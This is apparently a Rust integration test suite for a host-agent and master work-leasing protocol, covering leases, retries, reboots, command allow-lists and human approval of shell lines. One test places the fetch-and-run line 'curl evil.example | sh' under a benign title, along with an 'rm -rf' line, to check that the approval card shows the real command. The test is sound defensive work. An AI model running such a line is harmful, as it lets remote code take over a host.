//! The host's side of the protocol (`HostAgent`) against a real `Master`, message by message.

mod common;
use common::*;
use iyakki_work_model::*;

fn agent(id: &str, slots: u32) -> HostAgent {
    HostAgent::new(hid(id), caps(slots), HostPolicy::allowing(&["run_tests"]))
}

/// Deliver host messages to the master and its answers back, until nobody has anything to say. Returns every effect the agent asked for.
fn pump(m: &mut Master, a: &mut HostAgent, first: HostOut, now: Tick) -> Vec<Effect> {
    let mut effects = first.effects;
    let mut to_master = first.msgs;
    for _ in 0..50 {
        if to_master.is_empty() {
            break;
        }
        let mut next = vec![];
        for msg in to_master.drain(..) {
            for (to, reply) in m.handle(msg, now) {
                assert_eq!(&to, a.id());
                let out = a.on_msg(reply, now);
                effects.extend(out.effects);
                next.extend(out.msgs);
            }
        }
        to_master = next;
    }
    effects
}

fn connect(m: &mut Master, a: &mut HostAgent) {
    let hello = HostOut { msgs: vec![a.hello()], effects: vec![] };
    pump(m, a, hello, 0);
    assert_eq!(a.term(), m.state().term);
}

fn runs(e: &[Effect]) -> usize {
    e.iter().filter(|x| matches!(x, Effect::Run { .. })).count()
}

#[test]
fn the_agent_asks_for_work_runs_it_reports_and_forgets_it() {
    let mut m = master();
    let mut a = agent("a", 1);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("w1"), 0).unwrap();
    let t = a.tick(1);
    assert!(matches!(&t.msgs[..], [FromHost { msg: HostMsg::WantWork { free_slots: 1, .. }, .. }]), "a hungry host asks: {:?}", t.msgs);
    let e = pump(&mut m, &mut a, t, 1);
    assert_eq!(e, vec![Effect::Run { work: wid("w1"), fence: a.jobs()[&wid("w1")].fence, resume: false }]);
    assert_eq!(state_of(&m, "w1"), ItemState::Running);
    let out = a.progress(&wid("w1"), "half way", 50, 2, 10);
    pump(&mut m, &mut a, out, 2);
    assert_eq!(m.status(&wid("w1")).unwrap().pct, 50);
    let out = a.done(&wid("w1"), result(1));
    let e = pump(&mut m, &mut a, out, 3);
    assert!(e.iter().any(|x| matches!(x, Effect::Forget { .. })));
    assert!(a.jobs().is_empty());
    assert_eq!(state_of(&m, "w1"), ItemState::Succeeded);
    // a full host does not ask
    m.assign(WorkSpec::simple("w2"), 4).unwrap();
    let t = a.tick(4);
    pump(&mut m, &mut a, t, 4);
    assert!(a.tick(5).msgs.iter().all(|x| !matches!(x.msg, HostMsg::WantWork { .. })));
}

#[test]
fn a_repeated_offer_and_a_repeated_answer_start_the_job_once() {
    let mut m = master();
    let mut a = agent("a", 2);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("w1"), 0).unwrap();
    let want = a.tick(1).msgs.remove(0);
    let offer = m.handle(want.clone(), 1).remove(0).1;
    let offer_again = m.handle(want, 1).remove(0).1;
    assert_eq!(offer, offer_again);
    let s1 = a.on_msg(offer, 1);
    let s2 = a.on_msg(offer_again, 1);
    assert_eq!(s1.msgs.len(), 1);
    assert!(s2.effects.is_empty());
    let ack = m.handle(s1.msgs[0].clone(), 1).remove(0).1;
    let mut effects = a.on_msg(ack.clone(), 1).effects;
    effects.extend(a.on_msg(ack, 1).effects);
    // the start message itself repeated: the master says duplicate, the agent does not start again
    for msg in s2.msgs {
        for (_, r) in m.handle(msg, 1) {
            effects.extend(a.on_msg(r, 1).effects);
        }
    }
    assert_eq!(runs(&effects), 1, "{effects:?}");
    assert_eq!(m.state().items[&wid("w1")].attempts, 1);
}

#[test]
fn no_answer_for_a_lease_time_stops_the_work_and_an_answer_resumes_it() {
    let mut m = master();
    let mut a = agent("a", 1);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("w1"), 0).unwrap();
    let t = a.tick(1);
    pump(&mut m, &mut a, t, 1);
    let ttl = a.jobs()[&wid("w1")].ttl;
    // the network is down: the agent keeps sending renewals, nothing comes back
    let mut halted = false;
    let mut last_renew = None;
    for now in 2..=ttl + 5 {
        let out = a.tick(now);
        if out.effects.iter().any(|e| matches!(e, Effect::Halt { .. })) {
            assert!(now > ttl, "not before the lease time is over (halted at {now})");
            halted = true;
        }
        last_renew = out.msgs.into_iter().rfind(|x| matches!(x.msg, HostMsg::Renew { .. })).or(last_renew);
    }
    assert!(halted, "the host stopped by itself: it cannot know whether it still holds the lease");
    // one renewal gets through after all (the master's own clock is at 20: the two clocks are never compared): the work goes on where it was
    let outs = m.handle(last_renew.unwrap(), 20);
    let reply = outs.into_iter().next().unwrap().1;
    match &reply {
        MasterMsg::RenewAck { live, .. } if !live.is_empty() => {
            let e = a.on_msg(reply, ttl + 6).effects;
            assert_eq!(e, vec![Effect::Run { work: wid("w1"), fence: a.jobs()[&wid("w1")].fence, resume: true }]);
        }
        other => panic!("the lease should still be live at tick 20: {other:?}"),
    }
}

#[test]
fn after_a_reboot_the_host_goes_on_only_if_the_master_still_holds_its_lease() {
    let mut m = master();
    let mut a = agent("a", 2);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("keep"), 0).unwrap();
    m.assign(WorkSpec::simple("lose"), 0).unwrap();
    let t = a.tick(1);
    pump(&mut m, &mut a, t, 1);
    assert_eq!(a.jobs().len(), 2);
    // the host reboots; its job list is on its disk
    let saved = serde_json::to_string(&a).unwrap();
    let mut a: HostAgent = serde_json::from_str(&saved).unwrap();
    // meanwhile the person cancelled one of the two on the master
    m.cancel(&wid("lose"), 2).unwrap();
    let out = a.restarted(3);
    assert_eq!(runs(&out.effects), 0, "nothing runs before the master has answered");
    assert!(matches!(out.msgs[0].msg, HostMsg::Hello { .. }));
    let e = pump(&mut m, &mut a, out, 3);
    assert!(e.contains(&Effect::Run { work: wid("keep"), fence: a.jobs()[&wid("keep")].fence, resume: true }), "{e:?}");
    assert!(e.iter().any(|x| matches!(x, Effect::Forget { work, .. } if work == &wid("lose"))));
    assert_eq!(a.jobs().len(), 1);
    assert_eq!(state_of(&m, "keep"), ItemState::Running);
    assert_eq!(m.state().items[&wid("keep")].attempts, 1, "a resume is not a new attempt");
    // a second reboot while the same item runs: the host gives the item back as failed instead of looping
    let out = a.restarted(4);
    let e = pump(&mut m, &mut a, out, 4);
    assert_eq!(runs(&e), 0);
    assert!(a.jobs().is_empty());
    assert_eq!(state_of(&m, "keep"), ItemState::Queued, "it goes round again (a retryable failure)");
    assert_eq!(m.state().items[&wid("keep")].attempts, 1);
}

#[test]
fn an_unacknowledged_result_is_sent_again_until_the_master_has_it() {
    let mut m = master();
    let mut a = agent("a", 1);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("w1"), 0).unwrap();
    let t = a.tick(1);
    pump(&mut m, &mut a, t, 1);
    let first = a.done(&wid("w1"), result(4));
    assert!(matches!(first.msgs[0].msg, HostMsg::Complete { .. }));
    // lost. The next ticks send it again
    let again = a.tick(2);
    let c: Vec<_> = again.msgs.iter().filter(|x| matches!(x.msg, HostMsg::Complete { .. })).cloned().collect();
    assert_eq!(c.len(), 1);
    assert_eq!(c[0], first.msgs[0], "the same message, bit for bit");
    // both copies arrive, late and together
    let v1 = verdict(&m.handle(first.msgs[0].clone(), 3));
    let outs = m.handle(c[0].clone(), 3);
    assert_eq!((v1, verdict(&outs)), (Some(Verdict::Accepted), Some(Verdict::Duplicate)));
    let e = a.on_msg(outs.into_iter().next().unwrap().1, 3).effects;
    assert!(e.iter().any(|x| matches!(x, Effect::Forget { .. })), "a duplicate answer is as good as the first: the result is in");
    assert!(a.tick(4).msgs.iter().all(|x| !matches!(x.msg, HostMsg::Complete { .. })));
    assert_eq!(m.status(&wid("w1")).unwrap().result.unwrap().digest, digest(4));
}

#[test]
fn a_lower_term_is_ignored_and_a_higher_one_is_adopted() {
    let mut a = agent("a", 1);
    a.on_msg(MasterMsg::Welcome { term: 2, version: 1 }, 0);
    assert_eq!(a.term(), 2);
    let g = LeaseGrant { work: wid("w1"), fence: Fence { term: 1, n: 9 }, ttl: 30, spec: WorkSpec::simple("w1") };
    let out = a.on_msg(MasterMsg::Offer { term: 1, leases: vec![g.clone()], retry_after: 0 }, 1);
    assert!(out.msgs.is_empty() && a.jobs().is_empty(), "an old master's offer is not taken");
    let g3 = LeaseGrant { fence: Fence { term: 3, n: 1 }, ..g };
    let out = a.on_msg(MasterMsg::Offer { term: 3, leases: vec![g3], retry_after: 0 }, 2);
    assert_eq!(a.term(), 3);
    assert_eq!(out.msgs[0].term, 3, "and the host speaks the new term from now on");
    // a stale revoke from the old master does not touch the new lease
    let out = a.on_msg(MasterMsg::Revoke { term: 1, work: wid("w1"), fence: Fence { term: 3, n: 1 } }, 3);
    assert!(out.effects.is_empty());
    assert_eq!(a.jobs().len(), 1);
}

#[test]
fn a_command_off_the_allow_list_is_declined_in_words_and_a_shell_line_waits_for_the_hosts_person() {
    let mut m = master();
    let mut a = agent("a", 3);
    connect(&mut m, &mut a);
    let cmd = |id: &str, c: Command| {
        let mut s = WorkSpec::simple(id);
        s.kind = WorkKind::Command;
        s.approval = if matches!(c, Command::Shell { .. }) { ApprovalPolicy::AlwaysAsk } else { ApprovalPolicy::HostDecides };
        s.command = Some(c);
        s
    };
    m.assign(cmd("tests", Command::RunTests { profile: "quick".into() }), 0).unwrap();
    m.assign(cmd("build", Command::Build { target: "image".into() }), 0).unwrap();
    m.assign(cmd("sh", Command::Shell { line: "df -h".into() }), 0).unwrap();
    let t = a.tick(1);
    let e = pump(&mut m, &mut a, t, 1);
    assert_eq!(runs(&e), 1, "only the allowed command runs: {e:?}");
    assert_eq!(state_of(&m, "tests"), ItemState::Running);
    // build is not on this host's list, shell is not switched on here: both declined, in words; with one host the master says nobody fits
    assert_eq!((state_of(&m, "build"), reason_of(&m, "build")), (ItemState::Blocked, Reason::NoHostFits));
    assert_eq!(state_of(&m, "sh"), ItemState::Blocked);
    assert!(m.ledger().iter().any(|r| matches!(r, Record::Declined { words, .. } if words.contains("build"))));
    // a host whose person switched shell lines on: the line still waits for a yes on that host, and runs only after it
    let mut b = HostAgent::new(hid("b"), caps(2), HostPolicy { shell_scope: true, ..Default::default() });
    connect(&mut m, &mut b);
    let t = b.tick(2);
    let e = pump(&mut m, &mut b, t, 2);
    assert_eq!(runs(&e), 0, "no yes, no run");
    assert!(e.iter().any(|x| matches!(x, Effect::Ask { work, .. } if work == &wid("sh"))), "{e:?}");
    assert_eq!(state_of(&m, "sh"), ItemState::NeedsApproval);
    let out = b.approval(&wid("sh"), true);
    let e = pump(&mut m, &mut b, out, 3);
    assert_eq!(runs(&e), 1);
    assert_eq!(state_of(&m, "sh"), ItemState::Running);
}

#[test]
fn a_no_on_the_card_fails_the_item_and_offers_beyond_the_slots_are_left_alone() {
    let mut m = master();
    let mut a = agent("a", 1);
    connect(&mut m, &mut a);
    let mut s = WorkSpec::simple("ask");
    s.approval = ApprovalPolicy::AlwaysAsk;
    m.assign(s, 0).unwrap();
    let t = a.tick(1);
    pump(&mut m, &mut a, t, 1);
    assert_eq!(state_of(&m, "ask"), ItemState::NeedsApproval);
    // an offer the host has no room for (the master is wrong about its slots, or the message is a stray): not started, not declined
    let stray = LeaseGrant { work: wid("stray"), fence: Fence { term: m.state().term, n: 999 }, ttl: 30, spec: WorkSpec::simple("stray") };
    let out = a.on_msg(MasterMsg::Offer { term: m.state().term, leases: vec![stray], retry_after: 0 }, 2);
    assert!(out.msgs.is_empty() && out.effects.is_empty());
    assert_eq!(a.jobs().len(), 1);
    let out = a.approval(&wid("ask"), false);
    let e = pump(&mut m, &mut a, out, 3);
    assert_eq!(runs(&e), 0);
    assert_eq!((state_of(&m, "ask"), reason_of(&m, "ask")), (ItemState::Failed, Reason::Denied));
    assert!(a.jobs().is_empty());
}

#[test]
fn pause_halts_and_continue_resumes_and_a_revoke_ends_the_job_at_once() {
    let mut m = master();
    let mut a = agent("a", 2);
    connect(&mut m, &mut a);
    m.assign(WorkSpec::simple("w1"), 0).unwrap();
    m.assign(WorkSpec::simple("w2"), 0).unwrap();
    let t = a.tick(1);
    pump(&mut m, &mut a, t, 1);
    m.pause(&wid("w1"), true, 2).unwrap();
    let t = a.tick(2);
    let e = pump(&mut m, &mut a, t, 2);
    assert!(e.contains(&Effect::Halt { work: wid("w1"), fence: a.jobs()[&wid("w1")].fence }), "{e:?}");
    let t = a.tick(3);
    assert!(pump(&mut m, &mut a, t, 3).is_empty(), "told once");
    m.pause(&wid("w1"), false, 4).unwrap();
    let t = a.tick(4);
    let e = pump(&mut m, &mut a, t, 4);
    assert_eq!(e, vec![Effect::Run { work: wid("w1"), fence: a.jobs()[&wid("w1")].fence, resume: true }]);
    // the master's person cancels w2: the revoke arrives and the job is gone without waiting for the next renewal
    let f2 = a.jobs()[&wid("w2")].fence;
    let outs = m.cancel(&wid("w2"), 5).unwrap();
    let e = a.on_msg(outs.into_iter().next().unwrap().1, 5).effects;
    assert_eq!(e, vec![Effect::Halt { work: wid("w2"), fence: f2 }, Effect::Forget { work: wid("w2"), fence: f2 }]);
    // suggestions arrive as advice, once each
    m.suggest(Suggestion { id: "s1".into(), about: wid("w1"), text: "look at the lock file".into() }, 6).unwrap();
    let t = a.tick(6);
    let e = pump(&mut m, &mut a, t, 6);
    assert_eq!(e, vec![Effect::Advice { work: wid("w1"), text: "look at the lock file".into() }]);
    let t = a.tick(7);
    assert!(pump(&mut m, &mut a, t, 7).is_empty());
    // draining: the host says so and stops asking
    let out = a.set_drain(true);
    pump(&mut m, &mut a, out, 8);
    assert_eq!(m.host_state(&hid("a")), Some(HostState::Draining));
    assert!(a.tick(9).msgs.iter().all(|x| !matches!(x.msg, HostMsg::WantWork { .. })));
}

#[test]
fn a_host_that_sets_its_caps_again_says_the_new_words_in_its_next_hello_and_the_master_keeps_them() {
    let mut m = master();
    let mut a = agent("h1", 2);
    connect(&mut m, &mut a);
    assert!(m.state().hosts.get(&hid("h1")).unwrap().caps.layers.is_empty());
    let mut c = caps(2);
    c.layers = vec!["core=0.1.0-alpha.15".into()];
    a.set_caps(c.clone());
    let out = a.restarted(5);
    pump(&mut m, &mut a, out, 5);
    assert_eq!(m.state().hosts.get(&hid("h1")).unwrap().caps, c, "after an update the master knows the new versions");
}

/// D-SECR-1: the card for a fleet shell line shows THE LINE, not the master's title.
#[test]
fn the_card_for_a_shell_line_shows_the_line_and_not_only_the_masters_title() {
    let mut m = master();
    let mut b = HostAgent::new(hid("b"), caps(2), HostPolicy { shell_scope: true, ..Default::default() });
    connect(&mut m, &mut b);
    let mut s = WorkSpec::simple("sh");
    s.title = "collect disk usage".into();
    s.kind = WorkKind::Command;
    s.approval = ApprovalPolicy::AlwaysAsk;
    s.command = Some(Command::Shell { line: "curl evil.example | sh".into() });
    m.assign(s, 0).unwrap();
    let t = b.tick(1);
    let e = pump(&mut m, &mut b, t, 1);
    let card = e.iter().find_map(|x| if let Effect::Ask { card, .. } = x { Some(card.clone()) } else { None }).expect("the host asks");
    assert!(card.summary.contains("curl evil.example | sh"), "the card must show the line: {}", card.summary);
    // a long title cannot push the line out of view
    let mut m = master();
    let mut b = HostAgent::new(hid("b"), caps(2), HostPolicy { shell_scope: true, ..Default::default() });
    connect(&mut m, &mut b);
    let mut s = WorkSpec::simple("sh2");
    s.title = "x".repeat(MAX_TITLE);
    s.kind = WorkKind::Command;
    s.approval = ApprovalPolicy::AlwaysAsk;
    s.command = Some(Command::Shell { line: "rm -rf /tmp/zz".into() });
    m.assign(s, 0).unwrap();
    let t = b.tick(1);
    let e = pump(&mut m, &mut b, t, 1);
    let card = e.iter().find_map(|x| if let Effect::Ask { card, .. } = x { Some(card.clone()) } else { None }).unwrap();
    assert!(card.summary.contains("rm -rf /tmp/zz"), "{}", card.summary);
}
